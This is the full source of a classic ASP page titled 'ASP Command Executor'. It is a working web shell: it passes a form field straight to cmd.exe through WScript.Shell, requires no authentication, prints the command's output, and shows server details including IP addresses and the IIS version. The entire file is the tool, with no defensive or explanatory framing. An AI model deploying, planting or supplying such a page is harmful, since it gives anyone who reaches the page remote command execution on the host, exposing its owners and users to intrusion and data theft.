<%@ Language=VBScript CodePage=65001 %>
<%
' UTF-8 Encoding Setup
Response.CharSet = "UTF-8"

Dim shell, process, cmdPath, cmd, cmdOutput
Dim prepared, expanded, exePart, argPart, spPos, trimmedLower
Dim debugEnabled, debugInfo, finalCmd
cmdOutput = ""
debugInfo = ""
cmd = Request.Form("cmd")
debugEnabled = (Request.Form("debug") = "1")

' Execute command only if user provided input
If Len(Trim(cmd)) > 0 Then
    On Error Resume Next
    Set shell = Server.CreateObject("WScript.Shell")

    If Err.Number = 0 Then
        cmdPath = shell.ExpandEnvironmentStrings("%SystemRoot%\System32\cmd.exe")
    End If

    If Err.Number = 0 Then
        ' Step 1: Expand %VAR% environment variables in VBScript first.
        expanded = shell.ExpandEnvironmentStrings(cmd)

        ' Step 1b: Strip a leading "cmd.exe /c" or "cmd /c" if the user
        ' included it, because the wrapper already calls cmd.exe /d /c.
        trimmedLower = LCase(Trim(expanded))
        If Left(trimmedLower, 10) = "cmd.exe /c " Then
            expanded = Trim(Mid(Trim(expanded), 11))
        ElseIf Left(trimmedLower, 7) = "cmd /c " Then
            expanded = Trim(Mid(Trim(expanded), 8))
        End If

        ' Step 2: Auto-quote the first token if it looks like a path
        ' containing a space and is not already quoted.
        prepared = expanded
        If Left(Trim(prepared), 1) <> Chr(34) Then
            spPos = InStr(Trim(prepared), " ")
            If spPos > 0 Then
                exePart = Left(Trim(prepared), spPos - 1)
                argPart = Mid(Trim(prepared), spPos + 1)
                If InStr(exePart, ":") > 0 Or InStr(exePart, "\") > 0 Then
                    prepared = Chr(34) & exePart & Chr(34) & " " & argPart
                End If
            End If
        End If

        ' Step 3: Always prefix with "call". It safely handles built-in
        ' commands, quoted paths with spaces, and unquoted paths without
        ' triggering cmd /c's quote-stripping rule.
        finalCmd = Chr(34) & cmdPath & Chr(34) & " /d /c call " & prepared

        If debugEnabled Then
            debugInfo = debugInfo & "RAW INPUT       : [" & cmd & "]" & vbCrLf
            debugInfo = debugInfo & "AFTER EXPAND    : [" & expanded & "]" & vbCrLf
            debugInfo = debugInfo & "AFTER AUTOQUOTE : [" & prepared & "]" & vbCrLf
            debugInfo = debugInfo & "FINAL CMD       : [" & finalCmd & "]" & vbCrLf
        End If

        Set process = shell.Exec(finalCmd)
    End If

    If Err.Number = 0 Then
        process.StdIn.Close
        Dim stdOut, stdErr
        stdOut = process.StdOut.ReadAll
        stdErr = process.StdErr.ReadAll
        cmdOutput = stdOut
        If Len(stdErr) > 0 Then
            cmdOutput = cmdOutput & vbCrLf & "[STDERR]" & vbCrLf & stdErr
        End If
    End If

    If Err.Number <> 0 Then
        cmdOutput = "Error occurred. Windows error code: 0x" & Hex(Err.Number)
        Err.Clear
    ElseIf Len(Trim(cmdOutput)) = 0 Then
        cmdOutput = "The command executed successfully, but returned no output."
    End If

    Set process = Nothing
    Set shell = Nothing
    On Error GoTo 0
End If
%>
<!DOCTYPE html>
<html>
<head>
    <meta charset="utf-8">
    <title>ASP Command Executor</title>
    <style>
        body { font-family: Arial, sans-serif; margin: 30px; background-color: #f4f6f9; }
        .container { max-width: 800px; background: #fff; padding: 25px; border-radius: 8px; box-shadow: 0 2px 8px rgba(0,0,0,0.1); margin: 0 auto; }
        h2, h3 { color: #333; margin-top: 0; }
        input[type="text"] { width: 75%; padding: 8px; box-sizing: border-box; border: 1px solid #ccc; border-radius: 4px; font-family: monospace; }
        input[type="submit"] { padding: 8px 15px; background-color: #007bff; color: white; border: none; border-radius: 4px; cursor: pointer; font-weight: bold; }
        input[type="submit"]:hover { background-color: #0056b3; }
        pre { background: #f8f9fa; padding: 15px; border: 1px solid #ddd; border-radius: 4px; white-space: pre-wrap; word-break: break-all; font-family: monospace; }
        .debug { background: #fffbe6; border: 1px solid #ffe58f; }
        label.debug-label { font-size: 0.9em; color: #555; }
    </style>
</head>
<body>
<div class="container">
    <h2>ASP Command Executor</h2>

    <form method="post" action="">
        <div style="margin-bottom: 15px;">
            <label for="cmd"><strong>Enter CMD Command:</strong></label><br><br>
            <input type="text" id="cmd" name="cmd" value="<%= Server.HTMLEncode(cmd) %>" placeholder='e.g., dir "%PROGRAMFILES%"'>
            <input type="submit" value="Execute">
        </div>
        <div style="margin-bottom: 15px;">
            <label class="debug-label">
                <input type="checkbox" name="debug" value="1" <% If debugEnabled Then Response.Write "checked" %>>
                Show debug information
            </label>
        </div>
    </form>

    <h3>Server Information</h3>
    <pre>Server IP : <%= Server.HTMLEncode(Request.ServerVariables("LOCAL_ADDR")) %>
Client IP : <%= Server.HTMLEncode(Request.ServerVariables("REMOTE_ADDR")) %>
IIS Version : <%= Server.HTMLEncode(Request.ServerVariables("SERVER_SOFTWARE")) %></pre>

    <% If debugEnabled And Len(Trim(debugInfo)) > 0 Then %>
    <h3>Debug Information</h3>
    <pre class="debug"><%= Server.HTMLEncode(debugInfo) %></pre>
    <% End If %>

    <% If Len(Trim(cmd)) > 0 Then %>
    <h3>Command Execution Result: <code><%= Server.HTMLEncode(cmd) %></code></h3>
    <pre><%= Server.HTMLEncode(cmdOutput) %></pre>
    <% End If %>
</div>
</body>
</html>